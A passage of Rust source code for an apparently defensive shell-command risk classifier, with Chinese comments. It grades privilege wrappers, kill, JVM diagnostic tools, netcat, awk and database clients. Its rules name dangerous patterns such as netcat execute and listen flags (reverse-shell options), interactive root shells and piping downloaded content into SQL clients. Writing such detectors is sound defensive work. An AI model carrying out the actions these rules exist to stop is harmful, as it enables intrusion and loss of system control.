                    } else if takes_next_non_path {
                        i += 2;
                    } else {
                        i += 1;
                    }
                    continue;
                }
                i += 1;
                continue;
            }
        }
        if pattern_first && !skipped_pattern {
            skipped_pattern = true;
            i += 1;
            continue;
        }
        record_read_target(n, a, acc);
        i += 1;
    }
}

/// 判断服务名是否属于关键系统/网络/远程接入/防火墙服务（ADR-001 §2.1 #5）。
fn is_critical_service(unit: &str) -> bool {
    let base_name = unit.rsplit('/').next().unwrap_or(unit);
    let lower = base_name.to_ascii_lowercase();
    let trimmed = lower
        .strip_suffix(".service")
        .or_else(|| lower.strip_suffix(".socket"))
        .or_else(|| lower.strip_suffix(".target"))
        .or_else(|| lower.strip_suffix(".timer"))
        .or_else(|| lower.strip_suffix(".mount"))
        .or_else(|| lower.strip_suffix(".slice"))
        .or_else(|| lower.strip_suffix(".scope"))
        .or_else(|| lower.strip_suffix(".path"))
        .unwrap_or(&lower);
    let base = trimmed.split('@').next().unwrap_or(trimmed);
    base.starts_with("network")
        || base.starts_with("systemd-")
        || matches!(
            base,
            "sshd"
                | "ssh"
                | "openssh"
                | "openssh-server"
                | "dropbear"
                | "tailscaled"
                | "wireguard"
                | "wg-quick"
                | "netplan"
                | "dhclient"
                | "dhcpcd"
                | "wpa_supplicant"
                | "resolved"
                | "netfilter-persistent"
                | "firewalld"
                | "ufw"
                | "iptables"
                | "ip6tables"
                | "nftables"
                | "ebtables"
                | "fail2ban"
                | "apparmor"
                | "selinux"
                | "dbus"
                | "dbus-broker"
                | "udev"
                | "udevd"
                | "polkit"
                | "auditd"
                | "poweroff"
                | "reboot"
                | "halt"
                | "shutdown"
                | "rescue"
                | "emergency"
                | "multi-user"
                | "graphical"
                | "sysinit"
                | "basic"
                | "local-fs"
                | "remote-fs"
                | "init"
                | "getty"
                | "serial-getty"
        )
}

fn is_valid_kill_signal(sig: &str) -> bool {
    if sig.is_empty() {
        return false;
    }
    if sig.bytes().all(|b| b.is_ascii_digit()) {
        return sig.parse::<u32>().is_ok_and(|n| n <= 64);
    }
    let upper = sig.to_ascii_uppercase();
    let name = upper.strip_prefix("SIG").unwrap_or(&upper);
    matches!(
        name,
        "HUP"
            | "INT"
            | "QUIT"
            | "ILL"
            | "TRAP"
            | "ABRT"
            | "IOT"
            | "BUS"
            | "FPE"
            | "KILL"
            | "USR1"
            | "SEGV"
            | "USR2"
            | "PIPE"
            | "ALRM"
            | "TERM"
            | "STKFLT"
            | "CHLD"
            | "CLD"
            | "CONT"
            | "STOP"
            | "TSTP"
            | "TTIN"
            | "TTOU"
            | "URG"
            | "XCPU"
            | "XFSZ"
            | "VTALRM"
            | "PROF"
            | "WINCH"
            | "IO"
            | "POLL"
            | "PWR"
            | "SYS"
            | "INFO"
    )
}

fn is_positive_pid(w: &Word, min_pid: u64) -> bool {
    let Some(s) = w.as_static() else {
        return false;
    };
    !s.is_empty()
        && s.bytes().all(|b| b.is_ascii_digit())
        && s.parse::<u64>().is_ok_and(|pid| pid >= min_pid)
}

/// 校验 `kill` 是否仅向静态确定的普通业务进程 PID（> 1）发送已知信号（排除 PID 1、0、负 PID/进程组、动态变量）。
fn is_safe_normal_kill(args: &[Word]) -> bool {
    if args.is_empty() {
        return false;
    }
    let mut i = 0;
    let Some(first) = args[0].as_static() else {
        return false;
    };
    if matches!(first, "-s" | "-n" | "--signal") {
        let Some(sig) = args.get(1).and_then(Word::as_static) else {
            return false;
        };
        if !is_valid_kill_signal(sig) {
            return false;
        }
        i = 2;
    } else if let Some(sig) = first.strip_prefix("--signal=") {
        if !is_valid_kill_signal(sig) {
            return false;
        }
        i = 1;
    } else if first == "--"
        || (args.len() >= 2
            && first.starts_with('-')
            && !first.starts_with("--")
            && is_valid_kill_signal(&first[1..]))
    {
        i = 1;
    }
    if args.get(i).and_then(Word::as_static) == Some("--") {
        i += 1;
    }
    let targets = &args[i..];
    !targets.is_empty() && targets.iter().all(|w| is_positive_pid(w, 2))
}

/// 统一处理 `sudo` / `doas` / `pkexec` / `run0` 提权包装器（ADR-001 §2.1）。
fn priv_wrapper_cmd(n: &str, args: &[Word], ctx: &Ctx, acc: &mut Acc) -> bool {
    let mut i = 0;
    let mut preserve_env = false;
    let mut interactive_shell = false;
    let mut edit_mode = false;
    let mut info_only = false;
    let mut chroot_specified = false;
    let mut chdir_targets: Vec<Word> = Vec::new();

    while i < args.len() {
        let Some(a) = args[i].as_static() else { break };
        if a == "--" {
            i += 1;
            break;
        }
        if !(a.len() > 1 && a.starts_with('-')) {
            break;
        }
        match n {
            "sudo" => {
                if a == "--preserve-env" || a.starts_with("--preserve-env=") {
                    preserve_env = true;
                    i += 1;
                } else if matches!(a, "--login" | "--shell") {
                    interactive_shell = true;
                    i += 1;
                } else if a == "--edit" {
                    edit_mode = true;
                    i += 1;
                } else if a == "--chroot" {
                    chroot_specified = true;
                    i += 2;
                } else if a.starts_with("--chroot=") {
                    chroot_specified = true;
                    i += 1;
                } else if a == "--chdir" {
                    if let Some(dir) = args.get(i + 1) {
                        chdir_targets.push(dir.clone());
                    }
                    i += 2;
                } else if let Some(dir) = a.strip_prefix("--chdir=") {
                    chdir_targets.push(Word::Static(dir.to_string()));
                    i += 1;
                } else if matches!(
                    a,
                    "--list"
                        | "--validate"
                        | "--reset-timestamp"
                        | "--remove-timestamp"
                        | "--version"
                        | "--help"
                ) {
                    info_only = true;
                    i += 1;
                } else if matches!(
                    a,
                    "--user"
                        | "--group"
                        | "--host"
                        | "--prompt"
                        | "--role"
                        | "--type"
                        | "--close-from"
                        | "--other-user"
                        | "--command-timeout"
                ) {
                    i += 2;
                } else if a.starts_with("--") {
                    i += 1;
                } else {
                    // 短选项组：遇到带参选项字符后停止扫描，避免把 `-uadmin` 中的 `i` 误判为 `-i`。
                    let mut takes_next = false;
                    let chars: Vec<char> = a[1..].chars().collect();
                    for (idx, &ch) in chars.iter().enumerate() {
                        match ch {
                            'D' => {
                                if idx + 1 == chars.len() {
                                    if let Some(dir) = args.get(i + 1) {
                                        chdir_targets.push(dir.clone());
                                    }
                                    takes_next = true;
                                } else {
                                    let rest: String = chars[idx + 1..].iter().collect();
                                    chdir_targets.push(Word::Static(rest));
                                }
                                break;
                            }
                            'R' => {
                                chroot_specified = true;
                                if idx + 1 == chars.len() {
                                    takes_next = true;
                                }
                                break;
                            }
                            'u' | 'g' | 'p' | 'C' | 'U' | 'r' | 't' | 'T' => {
                                if idx + 1 == chars.len() {
                                    takes_next = true;
                                }
                                break;
                            }
                            'h' => {
                                // `sudo -h` 单独出现是帮助，`sudo -h <host>` 带主机参数。
                                if idx + 1 == chars.len() && i + 1 < args.len() {
                                    takes_next = true;
                                } else {
                                    info_only = true;
                                }
                                break;
                            }
                            'E' => preserve_env = true,
                            'i' | 's' => interactive_shell = true,
                            'e' => edit_mode = true,
                            'l' | 'v' | 'k' | 'K' | 'V' => info_only = true,
                            _ => {}
                        }
                    }
                    i += if takes_next { 2 } else { 1 };
                }
            }
            "doas" => {
                if matches!(a, "-u" | "-C") {
                    i += 2;
                } else if !a.starts_with("--") {
                    let mut takes_next = false;
                    let chars: Vec<char> = a[1..].chars().collect();
                    for (idx, &ch) in chars.iter().enumerate() {
                        match ch {
                            'u' | 'C' => {
                                if idx + 1 == chars.len() {
                                    takes_next = true;
                                }
                                break;
                            }
                            's' => interactive_shell = true,
                            'L' => info_only = true,
                            _ => {}
                        }
                    }
                    i += if takes_next { 2 } else { 1 };
                } else {
                    i += 1;
                }
            }
            "pkexec" => {
                if a == "--user" {
                    i += 2;
                } else if matches!(a, "--version" | "--help") {
                    info_only = true;
                    i += 1;
                } else {
                    i += 1;
                }
            }
            "run0" => {
                if a == "--setenv" {
                    preserve_env = true;
                    i += 2;
                } else if a.starts_with("--setenv=") {
                    preserve_env = true;
                    i += 1;
                } else if a == "--chdir" {
                    if let Some(dir) = args.get(i + 1) {
                        chdir_targets.push(dir.clone());
                    }
                    i += 2;
                } else if let Some(dir) = a.strip_prefix("--chdir=") {
                    chdir_targets.push(Word::Static(dir.to_string()));
                    i += 1;
                } else if matches!(
                    a,
                    "-u" | "--user"
                        | "-g"
                        | "--group"
                        | "--property"
                        | "--description"
                        | "--slice"
                        | "--machine"
                        | "--background"
                        | "--nice"
                        | "--unit"
                ) {
                    i += 2;
                } else if matches!(a, "--version" | "--help" | "-h") {
                    info_only = true;
                    i += 1;
                } else {
                    i += 1;
                }
            }
            _ => {
                i += 1;
            }
        }
    }

    let i = i.min(args.len());
    let mut sub = Acc::new();
    if chroot_specified {
        sub.dynamic(format!(
            "{n} 指定 --chroot / -R 切换根目录，执行内容不可静态确定"
        ));
    }
    for dir in &chdir_targets {
        record_read_target(n, dir, &mut sub);
    }
    let fetch = if edit_mode {
        write_cmd("sudoedit", &args[i..], &mut sub);
        false
    } else if interactive_shell {
        sub.add(
            L3,
            C::PrivilegeEscalation,
            format!("{n} 打开交互式提权 shell"),
        );
        if i < args.len() {
            analyze_argv(&args[i..], ctx, &mut sub)
        } else {
            false
        }
    } else if i >= args.len() {
        if !info_only {
            sub.add(
                L3,
                C::PrivilegeEscalation,
                format!("{n} 打开交互式提权 shell"),
            );
        }
        false
    } else {
        analyze_argv(&args[i..], ctx, &mut sub)
    };
    sub.apply_privilege(n, preserve_env);
    acc.merge(sub);
    fetch
}

/// 统一处理 `su` / `su -c` 提权包装器（ADR-001 §2.1）。
fn su_cmd(args: &[Word], ctx: &Ctx, acc: &mut Acc) {
    let mut sub = Acc::new();
    let mut scripts: Vec<Word> = Vec::new();
    let mut preserve_env = false;
    let mut custom_shell = false;
    let mut end_opts = false;
    let mut k = 0;

    while k < args.len() {
        let Some(a) = args[k].as_static() else {
            // 选项位置出现动态参数，保守视为可能透传环境变量。
            preserve_env = true;
            k += 1;
            continue;
        };
        if !end_opts {
            if a == "--" {
                end_opts = true;
                k += 1;
                continue;
            }
            if matches!(a, "-m" | "-p" | "--preserve-environment")
                || a.starts_with("--whitelist-environment=")
            {
                preserve_env = true;
                k += 1;
                continue;
            }
            if matches!(a, "-w" | "--whitelist-environment") {
                preserve_env = true;
                k += 2;
                continue;
            }
            if matches!(a, "-s" | "--shell") {
                custom_shell = true;
                k += 2;
                continue;
            }
            if a.starts_with("--shell=") {
                custom_shell = true;
                k += 1;
                continue;
            }
            if matches!(a, "-c" | "--command") {
                if let Some(w) = args.get(k + 1) {
                    scripts.push(w.clone());
                } else {
                    sub.fail("su -c 缺少命令参数");
                }
                k += 2;
                continue;
            }
            if let Some(cmd) = a.strip_prefix("--command=") {
                scripts.push(Word::Static(cmd.to_string()));
                k += 1;
                continue;
            }
            if matches!(a, "-g" | "--group" | "-G" | "--supp-group") {
                k += 2;
                continue;
            }
            if a.starts_with('-') && !a.starts_with("--") && a.len() > 1 {
                let mut takes_next = false;
                let chars: Vec<char> = a[1..].chars().collect();
                for (idx, &ch) in chars.iter().enumerate() {
                    match ch {
                        'm' | 'p' => preserve_env = true,
                        'w' => {
                            preserve_env = true;
                            if idx + 1 == chars.len() {
                                takes_next = true;
                            }
                            break;
                        }
                        'c' => {
                            if idx + 1 < chars.len() {
                                let rest: String = chars[idx + 1..].iter().collect();
                                scripts.push(Word::Static(rest));
                            } else {
                                if let Some(w) = args.get(k + 1) {
                                    scripts.push(w.clone());
                                } else {
                                    sub.fail("su -c 缺少命令参数");
                                }
                                takes_next = true;
                            }
                            break;
                        }
                        's' => {
                            custom_shell = true;
                            if idx + 1 == chars.len() {
                                takes_next = true;
                            }
                            break;
                        }
                        'g' | 'G' => {
                            if idx + 1 == chars.len() {
                                takes_next = true;
                            }
                            break;
                        }
                        _ => {}
                    }
                }
                k += if takes_next { 2 } else { 1 };
                continue;
            }
        }
        k += 1;
    }

    if custom_shell {
        sub.dynamic("su 通过 -s / --shell 指定自定义解释器执行");
    }

    if scripts.is_empty() {
        sub.add(L3, C::PrivilegeEscalation, "su 切换用户获得交互式 shell");
    } else {
        for script in scripts {
            match script {
                Word::Static(s) => {
                    if s.trim().is_empty() {
                        sub.fail("su -c 执行的命令为空");
                    } else {
                        nested_text(&s, ctx, &mut sub);
                    }
                }
                w @ Word::Dynamic(_) => shell_string(&w, ctx, &mut sub),
            }
        }
    }
    sub.apply_privilege("su", preserve_env);
    acc.merge(sub);
}

/// `jstack`：只读 JVM 线程栈诊断（ADR-001 §2.2），未知参数或 `-F` 强制挂载保守取 L3。
fn jstack_cmd(args: &[Word], acc: &mut Acc) {
    if args.iter().any(|w| w.as_static().is_none()) {
        acc.dynamic("jstack 参数无法静态确定");
        return;
    }
    let raw: Vec<&str> = args.iter().filter_map(Word::as_static).collect();
    if raw.len() == 1 && matches!(raw[0], "-h" | "-help" | "--help" | "-version" | "--version") {
        return;
    }
    let mut pids = 0usize;
    for &a in &raw {
        if a.starts_with('-') {
            // 排除 `-F` 与 `-m`（均通过 SA/ptrace 挂起目标 JVM，高影响）。
            let safe_opt = matches!(a, "-l" | "-e" | "-le" | "-el");
            if !safe_opt {
                acc.add(
                    L3,
                    C::UnknownCommand,
                    format!("jstack 含高影响或未识别参数 {}", short(a)),
                );
                return;
            }
        } else if a.bytes().all(|b| b.is_ascii_digit()) && a.parse::<u64>().is_ok_and(|p| p > 0) {
            pids += 1;
        } else {
            acc.add(
                L3,
                C::UnknownCommand,
                format!(
                    "jstack 目标参数 {} 非静态正整数 PID，保守按高风险处理",
                    short(a)
                ),
            );
            return;
        }
    }
    if pids != 1 {
        acc.add(L3, C::UnknownCommand, "jstack 参数不完整或含多余目标");
    }
}

/// `jstat`：只读 JVM GC/类加载统计（ADR-001 §2.2），排除 `-J*` 与未知参数。
fn jstat_cmd(args: &[Word], acc: &mut Acc) {
    if args.iter().any(|w| w.as_static().is_none()) {
        acc.dynamic("jstat 参数无法静态确定");
        return;
    }
    let raw: Vec<&str> = args.iter().filter_map(Word::as_static).collect();
    if raw.len() == 1
        && matches!(
            raw[0],
            "-options" | "-help" | "--help" | "-?" | "-h" | "-version" | "--version"
        )
    {
        return;
    }
    let mut has_stat_opt = false;
    let mut pos: Vec<&str> = Vec::new();
    let mut k = 0;
    while k < raw.len() {
        let a = raw[k];
        if a.starts_with('-') {
            if matches!(
                a,
                "-class"
                    | "-compiler"
                    | "-gc"
                    | "-gccapacity"
                    | "-gccause"
                    | "-gcmetacapacity"
                    | "-gcnew"
                    | "-gcnewcapacity"
                    | "-gcold"
                    | "-gcoldcapacity"
                    | "-gcpermcapacity"
                    | "-gcutil"
                    | "-printcompilation"
            ) {
                has_stat_opt = true;
                k += 1;
            } else if a == "-t" {
                k += 1;
            } else if a == "-h" {
                let Some(next) = raw.get(k + 1) else {
                    acc.add(L3, C::UnknownCommand, "jstat -h 缺少行号参数");
                    return;
                };
                if !next.bytes().all(|b| b.is_ascii_digit()) {
                    acc.add(L3, C::UnknownCommand, "jstat -h 参数非法");
                    return;
                }
                k += 2;
            } else if let Some(rest) = a.strip_prefix("-h")
                && !rest.is_empty()
                && rest.bytes().all(|b| b.is_ascii_digit())
            {
                k += 1;
            } else {
                acc.add(
                    L3,
                    C::UnknownCommand,
                    format!("jstat 含未识别或受限选项 {}", short(a)),
                );
                return;
            }
        } else {
            pos.push(a);
            k += 1;
        }
    }
    let is_interval = |s: &str| {
        let num = s
            .strip_suffix("ms")
            .or_else(|| s.strip_suffix('s'))
            .unwrap_or(s);
        !num.is_empty() && num.bytes().all(|b| b.is_ascii_digit())
    };
    let valid_pos = match pos.as_slice() {
        [pid] => {
            !pid.is_empty()
                && pid.bytes().all(|b| b.is_ascii_digit())
                && pid.parse::<u64>().is_ok_and(|p| p > 0)
        }
        [pid, interval] => {
            !pid.is_empty()
                && pid.bytes().all(|b| b.is_ascii_digit())
                && pid.parse::<u64>().is_ok_and(|p| p > 0)
                && is_interval(interval)
        }
        [pid, interval, count] => {
            !pid.is_empty()
                && pid.bytes().all(|b| b.is_ascii_digit())
                && pid.parse::<u64>().is_ok_and(|p| p > 0)
                && is_interval(interval)
                && !count.is_empty()
                && count.bytes().all(|b| b.is_ascii_digit())
        }
        _ => false,
    };
    if !(has_stat_opt && valid_pos) {
        acc.add(L3, C::UnknownCommand, "jstat 参数不符合只读白名单格式");
    }
}

/// `jcmd`：仅放行明确只读诊断子命令（ADR-001 §2.2），排除 `GC.run`/`GC.heap_dump`/`VM.set_flag` 等。
fn jcmd_cmd(args: &[Word], acc: &mut Acc) {
    if args.iter().any(|w| w.as_static().is_none()) {
        acc.dynamic("jcmd 参数无法静态确定");
        return;
    }
    let raw: Vec<&str> = args.iter().filter_map(Word::as_static).collect();
    if raw.is_empty()
        || (raw.len() == 1
            && matches!(
                raw[0],
                "-l" | "-h" | "-help" | "--help" | "-version" | "--version"
            ))
    {
        return;
    }
    if raw.len() < 2 {
        acc.add(L3, C::UnknownCommand, "jcmd 含未识别参数");
        return;
    }
    // 排除 `-J*`、`-f <file>` 与广播 PID 0。
    if raw[0].starts_with('-')
        || !raw[0].bytes().all(|b| b.is_ascii_digit())
        || !raw[0].parse::<u64>().is_ok_and(|pid| pid > 0)
    {
        acc.add(
            L3,
            C::UnknownCommand,
            format!(
                "jcmd 目标 {} 非静态正整数 PID，保守按高风险处理",
                short(raw[0])
            ),
        );
        return;
    }
    let sub = raw[1];
    let rest = &raw[2..];
    match sub {
        "help" if rest.len() <= 1 && rest.iter().all(|a| !a.starts_with('-')) => {}
        "VM.version" | "VM.uptime" | "GC.heap_info" | "PerfCounter.print" | "JFR.check"
        | "Compiler.queue" | "Compiler.codecache"
            if rest.is_empty() => {}
        "VM.flags" if rest.is_empty() || rest == ["-all"] => {}
        "Thread.print" if rest.iter().all(|a| matches!(*a, "-l" | "-e")) => {}
        "VM.native_memory"
            if !rest.is_empty()
                && rest.iter().all(|a| {
                    matches!(
                        *a,
                        "summary"
                            | "detail"
                            | "summary.diff"
                            | "detail.diff"
                            | "statistics"
                            | "scale=KB"
                            | "scale=MB"
                            | "scale=GB"
                    )
                }) => {}
        "VM.system_properties" | "VM.command_line" | "VM.info" if rest.is_empty() => {
            acc.add(
                L1,
                C::SensitiveRead,
                format!("jcmd {sub} 读取 JVM 属性或启动参数（可能含敏感配置）"),
            );
        }
        "GC.run"
        | "GC.run_finalization"
        | "GC.heap_dump"
        | "GC.class_histogram"
        | "VM.set_flag"
        | "VM.log"
        | "JFR.start"
        | "JFR.stop"
        | "JFR.dump"
        | "JFR.configure"
        | "ManagementAgent.start"
        | "ManagementAgent.start_local"
        | "ManagementAgent.stop" => {
            acc.add(
                L3,
                C::ServiceControl,
                format!("jcmd {sub} 会修改 JVM 状态、触发停顿或写文件"),
            );
        }
        "JVMTI.agent_load" | "JVMTI.data_dump" => {
            acc.add(L3, C::DynamicCode, format!("jcmd {sub} 加载或调用原生代理"));
        }
        _ => {
            acc.add(
                L3,
                C::UnknownCommand,
                format!("jcmd 子命令 {} 或参数不在只读白名单内", short(sub)),
            );
        }
    }
}

/// `jmap`：严格排除在只读白名单外（ADR-001 §2.2），`-histo:live` 会触发 Full GC。
fn jmap_cmd(args: &[Word], acc: &mut Acc) {
    let has_histo_live = args
        .iter()
        .filter_map(Word::as_static)
        .any(|a| a.contains("histo:live"));
    let has_dump = args
        .iter()
        .filter_map(Word::as_static)
        .any(|a| a.starts_with("-dump"));
    if has_histo_live {
        acc.add(
            L3,
            C::ServiceControl,
            "jmap -histo:live 会触发 Full GC 并导致 STW 停顿，严禁纳入只读白名单",
        );
    } else if has_dump {
        acc.add(
            L3,
            C::ServiceControl,
            "jmap -dump 会触发 STW 停顿并转储含敏感数据的堆内存",
        );
    } else {
        acc.add(
            L3,
            C::ServiceControl,
            "jmap 会暂停目标 JVM，保守按高风险处理",
        );
    }
}

/// `arthas`（`as.sh` / `arthas-boot` / `arthas-client`）：仅放行 `-c` 批处理中的明确只读子命令（ADR-001 §2.2）。
fn arthas_cmd(n: &str, args: &[Word], acc: &mut Acc) {
    if args.iter().any(|w| w.as_static().is_none()) {
        acc.dynamic(format!("{n} 参数无法静态确定"));
        return;
    }
    let raw: Vec<&str> = args.iter().filter_map(Word::as_static).collect();
    if raw.len() == 1 && matches!(raw[0], "-v" | "--version" | "-h" | "--help") {
        return;
    }
    let mut batch_cmds: Vec<&str> = Vec::new();
    let mut pids = 0usize;
    let mut k = 0;
    while k < raw.len() {
        let a = raw[k];
        if matches!(a, "-c" | "--command") {
            let Some(&cmd) = raw.get(k + 1) else {
                acc.add(L3, C::DynamicCode, format!("{n} -c 缺少命令参数"));
                return;
            };
            batch_cmds.push(cmd);
            k += 2;
        } else if let Some(cmd) = a.strip_prefix("--command=") {
            batch_cmds.push(cmd);
            k += 1;
        } else if matches!(
            a,
            "--select"
                | "--height"
                | "--width"
                | "--session-timeout"
                | "--telnet-port"
                | "--http-port"
                | "--target-ip"
        ) {
            if k + 1 >= raw.len() {
                acc.add(L3, C::UnknownCommand, format!("{n} 选项 {a} 缺少参数"));
                return;
            }
            k += 2;
        } else if a.starts_with("--select=")
            || a.starts_with("--height=")
            || a.starts_with("--width=")
            || a.starts_with("--session-timeout=")
            || a.starts_with("--telnet-port=")
            || a.starts_with("--http-port=")
            || a.starts_with("--target-ip=")
        {
            k += 1;
        } else if a.starts_with('-') {
            acc.add(
                L3,
                C::DynamicCode,
                format!("{n} 含非只读或未识别选项 {}", short(a)),
            );
            return;
        } else if a.bytes().all(|b| b.is_ascii_digit()) && a.parse::<u64>().is_ok_and(|p| p > 0) {
            pids += 1;
            k += 1;
        } else {
            acc.add(
                L3,
                C::UnknownCommand,
                format!("{n} 含未识别位置参数 {}", short(a)),
            );
            return;
        }
    }
    if pids > 1 {
        acc.add(L3, C::UnknownCommand, format!("{n} 包含多个目标 PID"));
        return;
    }
    if batch_cmds.is_empty() {
        acc.add(
            L3,
            C::DynamicCode,
            format!("{n} 交互模式可执行任意诊断与修改命令"),
        );
        return;
    }
    for cmd_str in batch_cmds {
        if cmd_str.trim().is_empty()
            || cmd_str.contains(['>', '|', '&', '`', '$', '\n', '\r', '\0'])
            || cmd_str.contains("<<")
        {
            acc.add(
                L3,
                C::DynamicCode,
                format!("{n} -c 命令含换行、重定向、管道或动态展开，保守按高风险处理"),
            );
            return;
        }
        let mut count = 0usize;
        for seg in cmd_str.split(';') {
            let seg = seg.trim();
            if seg.is_empty() {
                continue;
            }
            count += 1;
            let parts: Vec<&str> = seg.split_whitespace().collect();
            let sub = parts[0].to_ascii_lowercase();
            let sub_args = &parts[1..];
            match sub.as_str() {
                "dashboard" | "thread" | "jvm" | "memory" | "sc" | "sm" | "jad" | "version"
                | "help" | "session" | "quit" | "exit" => {}
                "classloader"
                    if !sub_args
                        .iter()
                        .any(|a| *a == "--load" || a.starts_with("--load=")) => {}
                "vmoption" if sub_args.len() <= 1 && !sub_args.iter().any(|a| a.contains('=')) => {}
                "logger" if is_readonly_arthas_logger(sub_args) => {}
                "sysprop" | "sysenv"
                    if sub_args.len() <= 1 && !sub_args.iter().any(|a| a.contains('=')) =>
                {
                    acc.add(
                        L1,
                        C::SensitiveRead,
                        format!("{n} {sub} 读取 JVM 系统属性或环境变量（可能含敏感信息）"),
                    );
                }
                _ => {
                    acc.add(
                        L3,
                        C::DynamicCode,
                        format!("{n} 子命令 {} 不在只读白名单内", short(parts[0])),
                    );
                    return;
                }
            }
        }
        if count == 0 {
            acc.add(L3, C::DynamicCode, format!("{n} -c 命令为空"));
            return;
        }
    }
}

/// 白名单校验 `arthas logger` 参数：仅允许只读查询选项，严禁 `-l`/`-l<level>`/`--level` 等改日志级别选项。
fn is_readonly_arthas_logger(args: &[&str]) -> bool {
    let mut k = 0;
    while k < args.len() {
        let a = args[k];
        match a {
            "-n" | "--name" | "-c" | "--classloader-hash" | "--classLoaderClass" => {
                if k + 1 >= args.len() {
                    return false;
                }
                k += 2;
            }
            "--include-no-appender" | "-h" | "--help" => {
                k += 1;
            }
            s if s.starts_with("--name=")
                || s.starts_with("--classloader-hash=")
                || s.starts_with("--classLoaderClass=") =>
            {
                k += 1;
            }
            _ => return false,
        }
    }
    true
}

/// `nc` / `netcat` / `ncat`：仅放行严格只读零 I/O 端口探测（`nc -zv <host> <port>`，ADR-001 §2.2）。
fn nc_cmd(n: &str, args: &[Word], acc: &mut Acc) {
    if args.iter().any(|w| w.as_static().is_none()) {
        acc.dynamic(format!("{n} 参数无法静态确定"));
        return;
    }
    let raw: Vec<&str> = args.iter().filter_map(Word::as_static).collect();
    let mut has_z = false;
    let mut has_exec_or_listen = false;
    let mut unknown_opt = false;
    let mut end_opts = false;
    let mut pos: Vec<&str> = Vec::new();
    let mut k = 0;

    while k < raw.len() {
        let a = raw[k];
        if !end_opts && a == "--" {
            end_opts = true;
            k += 1;
            continue;
        }
        if !end_opts && a.starts_with('-') && a.len() > 1 {
            if a.starts_with("--") {
                if matches!(a, "--verbose" | "--nodns" | "--udp") {
                    k += 1;
                } else if a == "--wait" {
                    if k + 1 >= raw.len() {
                        unknown_opt = true;
                    }
                    k += 2;
                } else if a.starts_with("--wait=") {
                    k += 1;
                } else if matches!(a, "--exec" | "--sh-exec" | "--lua-exec" | "--listen")
                    || a.starts_with("--exec=")
                    || a.starts_with("--sh-exec=")
                    || a.starts_with("--lua-exec=")
                {
                    has_exec_or_listen = true;
                    k += 1;
                } else {
                    unknown_opt = true;
                    k += 1;
                }
            } else {
                let mut takes_next = false;
                let chars: Vec<char> = a[1..].chars().collect();
                for (idx, &ch) in chars.iter().enumerate() {
                    match ch {
                        'z' => has_z = true,
                        'v' | 'n' | 'u' | '4' | '6' => {}
                        'w' | 'G' | 'i' => {
                            if idx + 1 == chars.len() {
                                if k + 1 >= raw.len() {
                                    unknown_opt = true;
                                }
                                takes_next = true;
                            }
                            break;
                        }
                        'e' | 'c' | 'l' => {
                            has_exec_or_listen = true;
                        }
                        _ => {
                            unknown_opt = true;
                        }
                    }
                }
                k += if takes_next { 2 } else { 1 };
            }
        } else {
            pos.push(a);
            k += 1;
        }
    }

    if has_exec_or_listen {
        acc.add(
            L3,
            C::DynamicCode,
            format!("{n} 执行外部命令或开启端口监听"),
        );
    } else if unknown_opt {
        acc.add(
            L3,
            C::UnknownCommand,
            format!("{n} 含非只读或未识别选项，保守按高风险处理"),
        );
    } else if has_z && pos.len() >= 2 {
        // 只读 `-z` 零 I/O 端口探测（L0；提权 L1）。
    } else {
        acc.add(
            L3,
            C::DynamicCode,
            format!("{n} 建立原始网络连接（非只读 -z 探测）"),
        );
    }
}

fn awk_cmd(n: &str, args: &[Word], acc: &mut Acc) {
    if has_flag(args, &["-f", "--file"]) {
        acc.dynamic(format!("{n} 执行脚本文件，内容不可知"));
        return;
    }
    let i = skip_opts(args, &["-F", "-v", "--assign", "--field-separator"]);
    let Some(prog) = args.get(i) else { return };
    match prog.as_static() {
        None => acc.dynamic(format!("{n} 程序文本无法静态确定")),
        Some(p) => {
            if p.contains("system") || p.contains('|') {
                acc.dynamic(format!("{n} 程序中调用外部命令"));
            } else if p.contains("> \"")
                || p.contains(">\"")
                || p.contains(">>")
                || p.contains("> $")
            {
                acc.add(L2, C::FileWrite, format!("{n} 程序中写文件"));
            }
        }
    }
    read_paths(n, args.get(i + 1..).unwrap_or(&[]), acc);
}

fn db_client(dialect: SqlDialect, args: &[Word], ctx: &Ctx, acc: &mut Acc, flags: &[&str]) {
    let mut query: Option<Word> = None;
    let mut has_file = false;
    for (k, a) in args.iter().enumerate() {
        let Some(s) = a.as_static() else { continue };
        if flags.contains(&s) {
            query = args.get(k + 1).cloned();
        } else if let Some(rest) = flags.iter().find_map(|f| s.strip_prefix(&format!("{f}="))) {
            query = Some(Word::Static(rest.to_string()));
        } else if flags[0].len() == 2
            && s.starts_with(flags[0])
            && s.len() > 2
            && !s.starts_with("--")
        {
            query = Some(Word::Static(s[2..].to_string()));
        } else if matches!(s, "-f" | "--file") || s.starts_with("--file=") {
            has_file = true;
        }
    }
    match query {
        Some(Word::Static(q)) => acc.absorb(&assess_sql(&q, dialect)),
        Some(Word::Dynamic(_)) => acc.dynamic("SQL 客户端执行的语句无法静态确定"),
        None if has_file => acc.dynamic("SQL 客户端执行脚本文件，内容不可知"),
        None => match &ctx.stdin {
            Stdin::Script(Word::Static(body)) => acc.absorb(&assess_sql(body, dialect)),
            Stdin::Network => acc.add(L3, C::RemoteScriptExec, "下载内容直接交给 SQL 客户端执行"),
            _ => acc.dynamic("SQL 客户端从标准输入读取语句，内容不可知"),
        },
    }
}

fn sqlite_client(args: &[Word], ctx: &Ctx, acc: &mut Acc) {
    let i = skip_opts(
        args,
        &[
            "-cmd",
            "-separator",
            "-newline",
            "-nullvalue",
            "-init",
            "-A",
        ],
    );
    let pos = &args[i.min(args.len())..];
    match pos.get(1) {
        Some(Word::Static(q)) => acc.absorb(&assess_sql(q, SqlDialect::Sqlite)),
        Some(Word::Dynamic(_)) => acc.dynamic("sqlite3 执行的语句无法静态确定"),
        None => match &ctx.stdin {
            Stdin::Script(Word::Static(body)) => acc.absorb(&assess_sql(body, SqlDialect::Sqlite)),
            Stdin::Network => acc.add(L3, C::RemoteScriptExec, "下载内容直接交给 sqlite3 执行"),
            _ => acc.dynamic("sqlite3 从标准输入读取语句，内容不可知"),
        },
    }
}

fn redis_client(args: &[Word], ctx: &Ctx, acc: &mut Acc) {
    if has_flag(
        args,
        &[
            "--scan",
            "--bigkeys",
            "--memkeys",
            "--hotkeys",
            "--keystats",
        ],
    ) {
        acc.add(L1, C::FullKeyspaceScan, "redis-cli 遍历全部键");
    }
    if has_flag(
        args,
        &[
            "--pipe",
            "--eval",
            "--rdb",
            "--functions-rdb",
            "--replica",
            "--slave",
        ],
    ) {
        acc.dynamic("redis-cli 执行批量导入、脚本或复制操作");
        return;
    }
    let i = skip_opts(
        args,
        &[
            "-h",
            "-p",
            "-s",
            "-a",
            "-u",
            "-n",
